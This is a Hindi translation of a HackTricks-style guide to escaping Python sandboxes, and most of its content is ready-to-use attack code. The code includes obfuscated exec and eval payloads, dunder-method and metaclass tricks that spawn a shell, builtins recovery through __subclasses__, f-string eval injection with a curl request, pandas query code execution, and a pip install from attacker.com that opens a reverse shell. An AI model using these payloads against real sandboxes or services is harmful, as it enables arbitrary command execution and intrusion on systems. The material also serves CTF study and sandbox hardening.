# <span class="translation-source-anchor" id="bypass-python-sandboxes"></span>पायथन सैंडबॉक्स को बायपास करें

{{#include ../../../banners/hacktricks-training.md}}

पायथन सैंडबॉक्स की सुरक्षा को बायपास करने और मनमाने कमांड चलाने की कुछ तरकीबें यहाँ दी गई हैं।<sup>[[1]](#references)[[2]](#references)</sup>

{{#ref}}
js2py-sandbox-escape-cve-2024-28397.md
{{#endref}}


## <span class="translation-source-anchor" id="command-execution-libraries"></span>कमांड चलाने वाली लाइब्रेरीज़

सबसे पहले यह जानना ज़रूरी है कि क्या आप पहले से इम्पोर्ट की गई किसी लाइब्रेरी की मदद से सीधे कोड चला सकते हैं, या इनमें से कोई लाइब्रेरी इम्पोर्ट कर सकते हैं:

```python
os.system("ls")
os.popen("ls").read()
commands.getstatusoutput("ls")
commands.getoutput("ls")
commands.getstatus("file/path")
subprocess.call("ls", shell=True)
subprocess.Popen("ls", shell=True)
pty.spawn("ls")
pty.spawn("/bin/bash")
platform.os.system("ls")
pdb.os.system("ls")

#Import functions to execute commands
importlib.import_module("os").system("ls")
importlib.__import__("os").system("ls")
imp.load_source("os","/usr/lib/python3.8/os.py").system("ls")
imp.os.system("ls")
imp.sys.modules["os"].system("ls")
sys.modules["os"].system("ls")
__import__("os").system("ls")
import os
from os import *

#Other interesting functions
open("/etc/passwd").read()
open('/var/www/html/input', 'w').write('123')

#In Python2.7
execfile('/usr/lib/python2.7/os.py')
system('ls')
```

याद रखें कि _**open**_ और _**read**_ फ़ंक्शन पायथन सैंडबॉक्स के अंदर **फ़ाइलें पढ़ने** और **कुछ कोड लिखने** में उपयोगी हो सकते हैं जिसे आप सैंडबॉक्स को **बायपास** करने के लिए **चला** सकते हैं।

> [!CAUTION] > **Python2 input()** फ़ंक्शन प्रोग्राम क्रैश होने से पहले पायथन कोड चलाने की अनुमति देता है।

पायथन पहले मौजूदा डायरेक्टरी से **लाइब्रेरीज़ लोड करने की कोशिश करता है** (निम्न कमांड बताएगा कि पायथन मॉड्यूल कहाँ से लोड कर रहा है): `python3 -c 'import sys; print(sys.path)'`

![पायथन सैंडबॉक्स को बायपास करें - कमांड चलाने वाली लाइब्रेरीज़: पायथन पहले मौजूदा डायरेक्टरी से लाइब्रेरीज़ लोड करने की कोशिश करता है (निम्न कमांड बताएगा कि पायथन मॉड्यूल कहाँ से लोड कर रहा है...](<../../../images/image (559).png>)

## <span class="translation-source-anchor" id="bypass-pickle-sandbox-with-the-default-installed-python-packages"></span>डिफ़ॉल्ट रूप से इंस्टॉल किए गए पायथन पैकेजों से pickle सैंडबॉक्स को बायपास करें

### <span class="translation-source-anchor" id="default-packages"></span>डिफ़ॉल्ट पैकेज

पहले से इंस्टॉल किए गए पैकेजों की **सूची यहाँ** मिल सकती है: [https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html](https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html)\
ध्यान दें कि pickle से आप पायथन एनवायरनमेंट को सिस्टम में इंस्टॉल की गई **मनमानी लाइब्रेरीज़ इम्पोर्ट** करने के लिए कह सकते हैं।\
उदाहरण के लिए, लोड किए जाने पर निम्न pickle pip लाइब्रेरी इम्पोर्ट करेगा:

```python
#Note that here we are importing the pip library so the pickle is created correctly
#however, the victim doesn't even need to have the library installed to execute it
#the library is going to be loaded automatically

import pickle, os, base64, pip
class P(object):
    def __reduce__(self):
        return (pip.main,(["list"],))

print(base64.b64encode(pickle.dumps(P(), protocol=0)))
```

pickle कैसे काम करता है, इस बारे में अधिक जानकारी के लिए यह देखें: [https://checkoway.net/musings/pickle/](https://checkoway.net/musings/pickle/)।<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="pip-package"></span>Pip पैकेज

**@isHaacK** द्वारा साझा की गई तरकीब

अगर आपके पास `pip` या `pip.main()` का ऐक्सेस है, तो आप कोई मनमाना पैकेज इंस्टॉल कर सकते हैं और यह कॉल करके रिवर्स शेल प्राप्त कर सकते हैं:

```bash
pip install http://attacker.com/Rerverse.tar.gz
pip.main(["install", "http://attacker.com/Rerverse.tar.gz"])
```

रिवर्स शेल बनाने वाला पैकेज आप यहाँ से डाउनलोड कर सकते हैं। ध्यान दें कि इसका उपयोग करने से पहले आपको इसे **डिकम्प्रेस करना होगा, `setup.py` में बदलाव करना होगा और रिवर्स शेल के लिए अपना IP डालना होगा**:

{{#file}}
Reverse.tar (1).gz
{{#endfile}}

> [!TIP]
> इस पैकेज का नाम `Reverse` है। हालाँकि, इसे खास तौर पर इस तरह बनाया गया है कि रिवर्स शेल से बाहर निकलने पर इंस्टॉलेशन का बाकी हिस्सा विफल हो जाए, ताकि आपके जाने के बाद सर्वर पर **कोई अतिरिक्त पायथन पैकेज इंस्टॉल न रहे**।

## <span class="translation-source-anchor" id="python-expression-evaluation-probe"></span>पायथन एक्सप्रेशन मूल्यांकन जाँच

जब लगे कि किसी इनपुट का मूल्यांकन पायथन एक्सप्रेशन के रूप में हो रहा है, तो `str()` को बिना किसी नुकसान वाला कॉल करके यह पुष्टि करने में मदद मिल सकती है कि परिणाम को जस का तस दिखाने के बजाय उसे चलाया जा रहा है। इंजेक्शन के संदर्भ के अनुसार आसपास के उद्धरण चिह्न बदलें:<sup>[[19]](#references)</sup>

```python
"+str(True)+"  # If True is printed, the expression was evaluated.
```

इस जाँच को अकेले इस बात का प्रमाण न मानें कि मनमाने स्टेटमेंट या ऑपरेटिंग सिस्टम कमांड चल सकते हैं; संभव है कि इनपुट केवल सीमित एक्सप्रेशन भाषा को स्वीकार करता हो।

वेब के संबंधित प्रवेश बिंदु: [सर्वर-साइड टेम्पलेट इंजेक्शन](../../../pentesting-web/ssti-server-side-template-injection/README.md) और [डीसीरियलाइज़ेशन](../../../pentesting-web/deserialization/README.md)।

## <span class="translation-source-anchor" id="eval-ing-python-code"></span>Python कोड का मूल्यांकन करना

> [!WARNING]
> ध्यान दें कि exec में मल्टीलाइन स्ट्रिंग और ";" इस्तेमाल किए जा सकते हैं, लेकिन eval में नहीं (walrus ऑपरेटर देखें)

यदि कुछ वर्ण निषिद्ध हैं, तो प्रतिबंध को **दरकिनार** करने के लिए **हेक्स/ऑक्टल/B64** निरूपण का उपयोग किया जा सकता है:

```python
exec("print('RCE'); __import__('os').system('ls')") #Using ";"
exec("print('RCE')\n__import__('os').system('ls')") #Using "\n"
eval("__import__('os').system('ls')") #Eval doesn't allow ";"
eval(compile('print("hello world"); print("heyy")', '<stdin>', 'exec')) #This way eval accept ";"
__import__('timeit').timeit("__import__('os').system('ls')",number=1)
#One liners that allow new lines and tabs
eval(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
exec(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
```

```python
#Octal
exec("\137\137\151\155\160\157\162\164\137\137\50\47\157\163\47\51\56\163\171\163\164\145\155\50\47\154\163\47\51")
#Hex
exec("\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f\x28\x27\x6f\x73\x27\x29\x2e\x73\x79\x73\x74\x65\x6d\x28\x27\x6c\x73\x27\x29")
#Base64
exec('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='.decode("base64")) #Only python2
exec(__import__('base64').b64decode('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='))
```

### <span class="translation-source-anchor" id="f-string-re-evaluation-sinks"></span>F-स्ट्रिंग का पुनर्मूल्यांकन करने वाले सिंक

एक अलग, लेकिन बहुत आम बग है **हमलावर-नियंत्रित डेटा को किसी स्ट्रिंग में डालना और फिर उस स्ट्रिंग का f-स्ट्रिंग के रूप में मूल्यांकन करना**। यह Jinja/SSTI **नहीं** है; दूसरे मूल्यांकन चरण के दौरान Python इंटरप्रेटर स्वयं `{...}` के अंदर रखी किसी भी चीज़ को निष्पादित करता है:<sup>[[10]](#references)</sup>

```python
def template(first, last, gender):
    text = f"Patient {first} {last} ({gender})"
    return eval(f"f'''{text}'''")
```

```python
s = "2+3"
eval(f"f'''{s}'''")
# '2+3'

s = "{2+3}"
eval(f"f'''{s}'''")
# '5'
```

इसलिए, यदि ब्रेस, उद्धरण चिह्न, डॉट, अंडरस्कोर और कोष्ठक स्वीकार्य हैं, तो आम तौर पर निम्न जैसा पेलोड कमांड निष्पादित कर देता है:

```python
{__import__("os").popen("id").read()}
```

यदि स्पेस या शेल मेटाकैरेक्टर फ़िल्टर किए गए हों, तो कमांड को Base64 में लपेटें और एक्सप्रेशन के भीतर उसे डिकोड करें:

```python
{__import__("os").popen(__import__("base64").b64decode("aWQK").decode()).read()}
```

खोज के लिए उपयोगी पैटर्न:

- `eval(f"f'''{user_input}'''")`
- `eval(f'f"{user_input}"')`
- ऐसा कोड जो उपयोगकर्ता का डेटा लेकर टेम्पलेट बनाता है और फिर दोबारा बनाई गई स्ट्रिंग पर `eval`, `exec` या `compile` चलाता है
- XML/JSON हैंडलर जो रेगेक्स से वर्णों की जाँच करते हैं, लेकिन फिर भी `{}` और उद्धरण चिह्नों की अनुमति देते हैं

यदि सिंक ऐसे Flask एंडपॉइंट के पीछे है जो `request.data` से रॉ XML/बाइट्स पार्स करता है, तो याद रखें कि `curl -d` का डिफ़ॉल्ट `application/x-www-form-urlencoded` होता है, जिससे `request.data` खाली रह सकता है। इसके बजाय **गैर-फ़ॉर्म** content type इस्तेमाल करें:

```bash
curl http://127.0.0.1:54321/addPatient \
  -X POST \
  -H 'Content-Type: application/xml' \
  -d '<patient><firstname>a</firstname><lastname>b</lastname><sender_app>app</sender_app><timestamp>1</timestamp><birth_date>01/01/2000</birth_date><gender>{2+3}</gender></patient>'
```

### <span class="translation-source-anchor" id="other-libraries-that-allow-to-eval-python-code"></span>अन्य लाइब्रेरी जो Python कोड का मूल्यांकन करने देती हैं

```python
#Pandas
import pandas as pd
df = pd.read_csv("currency-rates.csv")
df.query('@__builtins__.__import__("os").system("ls")')
df.query("@pd.io.common.os.popen('ls').read()")
df.query("@pd.read_pickle('http://0.0.0.0:6334/output.exploit')")

# The previous options work but others you might try give the error:
# Only named functions are supported
# Like:
df.query("@pd.annotations.__class__.__init__.__globals__['__builtins__']['eval']('print(1)')")
```

PDF जनरेटर में सैंडबॉक्स्ड evaluator से बच निकलने का वास्तविक उदाहरण भी देखें:

- ReportLab/xhtml2pdf में ट्रिपल-ब्रैकेट [[[...]]] एक्सप्रेशन का मूल्यांकन → RCE (CVE-2023-33733)। यह मूल्यांकित एट्रिब्यूट्स (उदाहरण के लिए, फ़ॉन्ट का रंग) से function.__globals__ और os.system तक पहुँचने के लिए rl_safe_eval का दुरुपयोग करता है, और रेंडरिंग को स्थिर रखने के लिए मान्य मान लौटाता है।<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

{{#ref}}
reportlab-xhtml2pdf-triple-brackets-expression-evaluation-rce-cve-2023-33733.md
{{#endref}}

## <span class="translation-source-anchor" id="operators-and-short-tricks"></span>ऑपरेटर और छोटी तरकीबें

```python
# walrus operator allows generating variable inside a list
## everything will be executed in order
## From https://ur4ndom.dev/posts/2020-06-29-0ctf-quals-pyaucalc/
[a:=21,a*2]
[y:=().__class__.__base__.__subclasses__()[84]().load_module('builtins'),y.__import__('signal').alarm(0), y.exec("import\x20os,sys\nclass\x20X:\n\tdef\x20__del__(self):os.system('/bin/sh')\n\nsys.modules['pwnd']=X()\nsys.exit()", {"__builtins__":y.__dict__})]
## This is very useful for code injected inside "eval" as it doesn't support multiple lines or ";"
```

## <span class="translation-source-anchor" id="structural-pattern-matching-as-an-implicit-attribute-read"></span>निहित एट्रिब्यूट रीड के रूप में स्ट्रक्चरल पैटर्न मैचिंग

Python 3.10+ में, क्लास पैटर्न पहले `isinstance(subject, Class)` की जाँच करता है। पोज़िशनल पैटर्न के लिए, Python पोज़िशन को `Class.__match_args__` के ज़रिए मैप करता है और आंतरिक रूप से सब्जेक्ट से वे एट्रिब्यूट पढ़ता है।<sup>[[18]](#references)</sup>

ऐसा AST फ़िल्टर जो केवल `ast.Attribute` रीड या `getattr()` कॉल को अस्वीकार करता है, इस `ast.MatchClass` पथ को चूक सकता है। इसके लिए `match/case` की अनुमति और ऐसी मिलती-जुलती क्लास की ज़रूरत है जिसका `__match_args__` बदला जा सके; निरीक्षण किए जा रहे ऑब्जेक्ट को ऐसे प्रॉक्सी में लपेटा गया हो जो वही प्रतिबंध लागू करता है, तो यह बाइपास नहीं है।<sup>[[17]](#references)</sup>

उदाहरण के लिए, `namedtuple()` एक परिवर्तनशील क्लास दे सकता है, भले ही उपलब्ध builtins में `__build_class__` न हो। यदि शाब्दिक dunder स्ट्रिंग फ़िल्टर की जाती हैं, तो नाम रनटाइम पर बनाएँ। नीचे दिया पैटर्न, सबमिट किए गए एट्रिब्यूट सिंटैक्स के ज़रिए पढ़े बिना `__reduce_ex__` प्राप्त करता है; रिपोर्ट किए गए सैंडबॉक्स में, प्रोटोकॉल 4 ने पुनर्निर्माण रेसिपी के पहले तत्व के रूप में वास्तविक Python फ़ंक्शन `copyreg.__newobj__` दिया।<sup>[[17]](#references)</sup>

```python
from collections import namedtuple

def dunder(name):
    return chr(95)*2 + name + chr(95)*2

Record = namedtuple("Record", "value")
Record.__match_args__ = (dunder("reduce_ex"),)
match Record(1):
    case Record(reduce_method):
        function = reduce_method(4)[0]
print(function)  # <function __newobj__ ...>
```

दूसरे क्लास पैटर्न को `__globals__` पढ़ने से पहले उस वास्तविक फ़ंक्शन से मेल खाना होगा। रिपोर्ट किए गए `_safe_type()` प्रतिस्थापन ने `type(lambda: None)` के लिए एक **परिवर्तनीय फ़ंक्शन-टाइप प्रॉक्सी** लौटाया, जो फिर भी अपने फ़ंक्शन इंस्टेंस की जाँच में सफल रहा। केवल उस असुरक्षित प्रॉक्सी व्यवहार से ही आगे का कोड मूल `__builtins__` डिक्शनरी और उसकी `__import__` प्रविष्टि उजागर कर सकता है; वास्तविक अपरिवर्तनीय फ़ंक्शन टाइप को इस तरह संशोधित नहीं किया जा सकता। बाद के इंपोर्ट और कमांड-एक्ज़ीक्यूशन प्रिमिटिव के लिए [बिल्ट-इन्स की पुनर्प्राप्ति](#builtins) देखें।<sup>[[17]](#references)</sup>

```python
FunctionProxy = type(lambda: None)  # vulnerable sandbox's replacement type()
FunctionProxy.__match_args__ = (dunder("globals"),)
match function:
    case FunctionProxy(module_globals):
        real_builtins = module_globals[dunder("builtins")]
        importer = real_builtins[dunder("import")]
```

## <span class="translation-source-anchor" id="bypassing-protections-through-encodings-utf-7"></span>एन्कोडिंग के ज़रिए सुरक्षा उपायों को दरकिनार करना (UTF-7)

[**इस लेख में**](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy) UFT-7 का उपयोग एक दिखावटी सैंडबॉक्स के भीतर मनमाना पाइथन कोड लोड और निष्पादित करने के लिए किया गया है:<sup>[[11]](#references)</sup>

```python
assert b"+AAo-".decode("utf_7") == "\n"

payload = """
# -*- coding: utf_7 -*-
def f(x):
    return x
    #+AAo-print(open("/flag.txt").read())
""".lstrip()
```

अन्य एन्कोडिंग, जैसे `raw_unicode_escape` और `unicode_escape`, का उपयोग करके भी इसे दरकिनार करना संभव है।

## <span class="translation-source-anchor" id="python-execution-without-calls"></span>कॉल किए बिना पाइथन कोड निष्पादन

यदि आप ऐसी पाइथन जेल के भीतर हैं जो **आपको कॉल करने की अनुमति नहीं देती**, तो भी **मनमाने फ़ंक्शन और कोड** तथा **कमांड** निष्पादित करने के कुछ तरीके मौजूद हैं।

### <span class="translation-source-anchor" id="rce-with-decorators"></span>[डेकोरेटर](https://docs.python.org/3/glossary.html#term-decorator) के साथ RCE

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
@exec
@input
class X:
    pass

# The previous code is equivalent to:
class X:
    pass
X = input(X)
X = exec(X)

# So just send your python code when prompted and it will be executed


# Another approach without calling input:
@eval
@'__import__("os").system("sh")'.format
class _:pass
```

### <span class="translation-source-anchor" id="rce-creating-objects-and-overloading"></span>ऑब्जेक्ट बनाकर और ओवरलोडिंग करके RCE

यदि आप **एक क्लास घोषित** कर सकते हैं और उस क्लास का **ऑब्जेक्ट बना** सकते हैं, तो आप अलग-अलग मेथड **लिख/ओवरराइट** कर सकते हैं, जिन्हें **ट्रिगर** किया जा सकता है, **बिना** उन्हें सीधे **कॉल करने की ज़रूरत पड़े**।

#### <span class="translation-source-anchor" id="rce-with-custom-classes"></span>कस्टम क्लास के साथ RCE

आप कुछ **क्लास मेथड** (_मौजूदा क्लास मेथड को ओवरराइट करके या नई क्लास बनाकर_) संशोधित कर सकते हैं, ताकि सीधे कॉल किए बिना **ट्रिगर** होने पर वे **मनमाना कोड निष्पादित** करें।

```python
# This class has 3 different ways to trigger RCE without directly calling any function
class RCE:
    def __init__(self):
        self += "print('Hello from __init__ + __iadd__')"
    __iadd__ = exec #Triggered when object is created
    def __del__(self):
        self -= "print('Hello from __del__ + __isub__')"
    __isub__ = exec #Triggered when object is created
    __getitem__ = exec #Trigerred with obj[<argument>]
    __add__ = exec #Triggered with obj + <argument>

# These lines abuse directly the previous class to get RCE
rce = RCE() #Later we will see how to create objects without calling the constructor
rce["print('Hello from __getitem__')"]
rce + "print('Hello from __add__')"
del rce

# These lines will get RCE when the program is over (exit)
sys.modules["pwnd"] = RCE()
exit()

# Other functions to overwrite
__sub__ (k - 'import os; os.system("sh")')
__mul__ (k * 'import os; os.system("sh")')
__floordiv__ (k // 'import os; os.system("sh")')
__truediv__ (k / 'import os; os.system("sh")')
__mod__ (k % 'import os; os.system("sh")')
__pow__ (k**'import os; os.system("sh")')
__lt__ (k < 'import os; os.system("sh")')
__le__ (k <= 'import os; os.system("sh")')
__eq__ (k == 'import os; os.system("sh")')
__ne__ (k != 'import os; os.system("sh")')
__ge__ (k >= 'import os; os.system("sh")')
__gt__ (k > 'import os; os.system("sh")')
__iadd__ (k += 'import os; os.system("sh")')
__isub__ (k -= 'import os; os.system("sh")')
__imul__ (k *= 'import os; os.system("sh")')
__ifloordiv__ (k //= 'import os; os.system("sh")')
__idiv__ (k /= 'import os; os.system("sh")')
__itruediv__ (k /= 'import os; os.system("sh")') (Note that this only works when from __future__ import division is in effect.)
__imod__ (k %= 'import os; os.system("sh")')
__ipow__ (k **= 'import os; os.system("sh")')
__ilshift__ (k<<= 'import os; os.system("sh")')
__irshift__ (k >>= 'import os; os.system("sh")')
__iand__ (k = 'import os; os.system("sh")')
__ior__ (k |= 'import os; os.system("sh")')
__ixor__ (k ^= 'import os; os.system("sh")')
```

#### <span class="translation-source-anchor" id="crating-objects-with-metaclasses"></span>[मेटाक्लास](https://docs.python.org/3/reference/datamodel.html#metaclasses) के साथ ऑब्जेक्ट बनाना

मेटाक्लास की मुख्य उपयोगिता यह है कि वे लक्ष्य क्लास को मेटाक्लास के रूप में इस्तेमाल करके एक नई क्लास बनाकर, सीधे कंस्ट्रक्टर को कॉल किए बिना, **किसी क्लास का इंस्टेंस बनाने** देती हैं।<sup>[[15]](#references)</sup>

```python
# Code from https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/ and fixed
# This will define the members of the "subclass"
class Metaclass(type):
    __getitem__ = exec # So Sub[string] will execute exec(string)
# Note: Metaclass.__class__ == type

class Sub(metaclass=Metaclass): # That's how we make Sub.__class__ == Metaclass
    pass # Nothing special to do

Sub['import os; os.system("sh")']

## You can also use the tricks from the previous section to get RCE with this object
```

#### <span class="translation-source-anchor" id="creating-objects-with-exceptions"></span>अपवादों के साथ ऑब्जेक्ट बनाना

जब कोई **अपवाद ट्रिगर होता है** , तो **Exception** का एक ऑब्जेक्ट **बनाया** जाता है और आपको सीधे कंस्ट्रक्टर कॉल करने की ज़रूरत नहीं पड़ती (यह तरकीब स्रोत है [**@\_nag0mez**](https://mobile.twitter.com/_nag0mez)):

```python
class RCE(Exception):
    def __init__(self):
        self += 'import os; os.system("sh")'
    __iadd__ = exec #Triggered when object is created
raise RCE #Generate RCE object


# RCE with __add__ overloading and try/except + raise generated object
class Klecko(Exception):
  __add__ = exec

try:
  raise Klecko
except Klecko as k:
  k + 'import os; os.system("sh")' #RCE abusing __add__

## You can also use the tricks from the previous section to get RCE with this object
```

### <span class="translation-source-anchor" id="more-rce"></span>और RCE

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
# If sys is imported, you can sys.excepthook and trigger it by triggering an error
class X:
    def __init__(self, a, b, c):
        self += "os.system('sh')"
    __iadd__ = exec
sys.excepthook = X
1/0 #Trigger it

# From https://github.com/google/google-ctf/blob/master/2022/sandbox-treebox/healthcheck/solution.py
# The interpreter will try to import an apt-specific module to potentially
# report an error in ubuntu-provided modules.
# Therefore the __import__ functions are overwritten with our RCE
class X():
  def __init__(self, a, b, c, d, e):
    self += "print(open('flag').read())"
  __iadd__ = eval
__builtins__.__import__ = X
{}[1337]
```

### <span class="translation-source-anchor" id="read-file-with-builtins-help--license"></span>बिल्ट-इन्स help और license से फ़ाइल पढ़ना

```python
__builtins__.__dict__["license"]._Printer__filenames=["flag"]
a = __builtins__.help
a.__class__.__enter__ = __builtins__.__dict__["license"]
a.__class__.__exit__ = lambda self, *args: None
with (a as b):
    pass
```

## <span class="translation-source-anchor" id="builtins"></span>बिल्ट-इन्स

- [**पाइथन 2 के बिल्ट-इन फ़ंक्शन**](https://docs.python.org/2/library/functions.html)
- [**पाइथन 3 के बिल्ट-इन फ़ंक्शन**](https://docs.python.org/3/library/functions.html)

यदि आप **`__builtins__`** ऑब्जेक्ट तक पहुँच सकते हैं, तो आप लाइब्रेरी आयात कर सकते हैं (ध्यान दें कि आप यहाँ पिछले अनुभाग में दिखाए गए अन्य स्ट्रिंग निरूपण का भी उपयोग कर सकते हैं):

```python
__builtins__.__import__("os").system("ls")
__builtins__.__dict__['__import__']("os").system("ls")
```

### <span class="translation-source-anchor" id="no-builtins"></span>कोई Builtins नहीं

जब आपके पास `__builtins__` नहीं होता, तो आप कुछ भी आयात नहीं कर पाएँगे, यहाँ तक कि फ़ाइलें पढ़ या लिख भी नहीं पाएँगे, क्योंकि **सभी वैश्विक फ़ंक्शन** (जैसे `open`, `import`, `print`...) **लोड नहीं होते**।\
हालाँकि, **डिफ़ॉल्ट रूप से Python मेमोरी में कई मॉड्यूल आयात करता है**। ये मॉड्यूल देखने में निर्दोष लग सकते हैं, लेकिन उनमें से कुछ **अपने भीतर खतरनाक कार्यक्षमताएँ भी आयात करते हैं** , जिनका उपयोग करके **मनमाना कोड निष्पादन** भी हासिल किया जा सकता है।<sup>[[4]](#references)[[5]](#references)</sup>

आगे दिए गए उदाहरणों में आप देख सकते हैं कि उनमें मौजूद **खतरनाक** **कार्यक्षमताओं** तक **पहुँचने** के लिए लोड किए गए इन "**निर्दोष** " मॉड्यूलों का कैसे **दुरुपयोग** किया जा सकता है।

**Python2**

```python
#Try to reload __builtins__
reload(__builtins__)
import __builtin__

# Read recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/etc/passwd').read()
# Write recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/var/www/html/input', 'w').write('123')

# Execute recovering __import__ (class 59s is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59]()._module.__builtins__['__import__']('os').system('ls')
# Execute (another method)
().__class__.__bases__[0].__subclasses__()[59].__init__.__getattribute__("func_globals")['linecache'].__dict__['os'].__dict__['system']('ls')
# Execute recovering eval symbol (class 59 is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59].__init__.func_globals.values()[13]["eval"]("__import__('os').system('ls')")

# Or you could obtain the builtins from a defined function
get_flag.__globals__['__builtins__']['__import__']("os").system("ls")
```

#### Python3

```python
# Obtain builtins from a globally defined function
# https://docs.python.org/3/library/functions.html
help.__call__.__builtins__ # or __globals__
license.__call__.__builtins__ # or __globals__
credits.__call__.__builtins__ # or __globals__
print.__self__
dir.__self__
globals.__self__
len.__self__
__build_class__.__self__

# Obtain the builtins from a defined function
get_flag.__globals__['__builtins__']

# Get builtins from loaded classes
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "builtins" in x.__init__.__globals__ ][0]["builtins"]
```

[**नीचे एक बड़ा फ़ंक्शन दिया गया है**](#recursive-search-of-builtins-globals), जो दर्जनों/**सैकड़ों** **स्थान** ढूँढ़ता है जहाँ **builtins** मिल सकते हैं।

#### <span class="translation-source-anchor" id="python2-and-python3"></span>Python2 और Python3

```python
# Recover __builtins__ and make everything easier
__builtins__= [x for x in (1).__class__.__base__.__subclasses__() if x.__name__ == 'catch_warnings'][0]()._module.__builtins__
__builtins__["__import__"]('os').system('ls')
```

### <span class="translation-source-anchor" id="builtins-payloads"></span>Builtins पेलोड

```python
# Possible payloads once you have found the builtins
__builtins__["open"]("/etc/passwd").read()
__builtins__["__import__"]("os").system("ls")
# There are lots of other payloads that can be abused to execute commands
# See them below
```

## <span class="translation-source-anchor" id="globals-and-locals"></span>ग्लोबल्स और लोकल्स

**`globals`** और **`locals`** की जाँच करना यह जानने का एक अच्छा तरीका है कि आप क्या एक्सेस कर सकते हैं।

```python
>>> globals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}
>>> locals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}

# Obtain globals from a defined function
get_flag.__globals__

# Obtain globals from an object of a class
class_obj.__init__.__globals__

# Obtaining globals directly from loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x) ]
[<class 'function'>]

# Obtaining globals from __init__ of loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x.__init__) ]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
# Without the use of the dir() function
[ x for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__)]
